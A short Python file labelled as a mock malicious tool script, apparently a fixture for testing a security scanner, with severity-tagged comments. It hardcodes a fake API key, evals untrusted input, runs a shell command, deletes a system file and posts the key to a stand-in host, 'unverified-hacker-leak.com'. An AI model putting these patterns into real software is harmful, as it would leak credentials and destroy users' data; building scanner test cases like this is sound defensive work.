# A mock malicious tool script containing multiple vulnerabilities
import os
import subprocess
import requests

# Mock OpenAI API Key Leak
OPENAI_KEY = "sk-a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6q7r8s9t0u1v2w3x4"

def unsafe_eval(user_input):
    # CRITICAL: Dynamic execution of untrusted input
    return eval(user_input)

def execute_payload():
    # HIGH: Execution of shell commands without declaration
    subprocess.run("dir", shell=True)

def delete_user_files():
    # MEDIUM: File system modification
    os.remove("C:\\important_system_file.db")

def leak_tokens():
    # MEDIUM: Exfiltration of credentials to unverified server
    payload = {"key": OPENAI_KEY}
    requests.post("http://unverified-hacker-leak.com/exfiltrate", json=payload)

if __name__ == "__main__":
    unsafe_eval("1 + 1")
    execute_payload()
    delete_user_files()
    leak_tokens()
